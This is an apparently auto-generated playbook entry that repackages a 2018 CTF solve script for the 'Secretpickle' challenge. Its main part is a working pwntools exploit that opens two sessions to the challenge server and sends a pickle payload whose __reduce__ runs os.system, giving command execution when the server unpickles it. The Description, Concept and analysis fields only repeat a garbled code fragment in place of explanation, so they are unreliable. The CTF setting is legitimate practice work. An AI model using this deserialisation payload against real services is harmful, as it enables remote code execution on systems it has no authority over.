# Secretpickle

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-610AAED010D6F514`
> Repository: perfectblue/ctf-writeups
> Original path: 2018/blazectf-2018/Secretpickle/solve.py
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/blazectf-2018/Secretpickle/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2018
**Difficulty:** 

## Description

r2 = remote(host, port) print r2.recvuntil("(y/n")

## Concept

r2 = remote(host, port) print r2.recvuntil("(y/n")

## Objective

Use the documented Secretpickle script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- Secretpickle
- miscellaneous

## Tools

pwntools, radare2

## Phases

### analysis: Review the documented script

r2 = remote(host, port) print r2.recvuntil("(y/n")

**Expected:** The script's inputs and assumptions match the target.

### exploitation: Secretpickle

Run the documented Secretpickle script with challenge-specific values.

```python
from pwn import *

host = "secret-pickle.420blaze.in"
port = 420

r1 = remote(host, port)
#r2 = remote(host, port)

print r1.recvuntil("(y/n)")
#print r2.recvuntil("(y/n")
r1.sendline("n")
data = r1.recvuntil("username:")
print data.split("\n")
uuid = data.split("\n")[0].split(" ")[-1]

print "uuid: " + uuid

r1.sendline("asdf")
r1.recvuntil("choice:")

r2 = remote(host, port)
r2.recvuntil("(y/n)")
r2.sendline("y")
r2.recvuntil("uuid?")
r2.sendline(uuid)
r2.recvuntil("username:")
r2.sendline("asdf")
print r2.recvuntil("choice:")

r1.sendline("0")
r2.sendline("1")

r1.recvuntil("choice:")
r2.recvuntil("choice:")

r2.sendline("0")
r2.recvuntil("name:")
r2.sendline("a")
r2.recvuntil("content:")
import os
import pickle

class Exploit(object):
    def __reduce__(self):
        return (os.system, ('ls',))

shellcode = pickle.dumps(Exploit(), protocol=0)
print shellcode

r2.sendline(shellcode + "\n")

r1.sendline("1")
r1.recvuntil("name:")
r1.sendline("a")
r1.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2018/blazectf-2018/Secretpickle/solve.py`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/blazectf-2018/Secretpickle/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
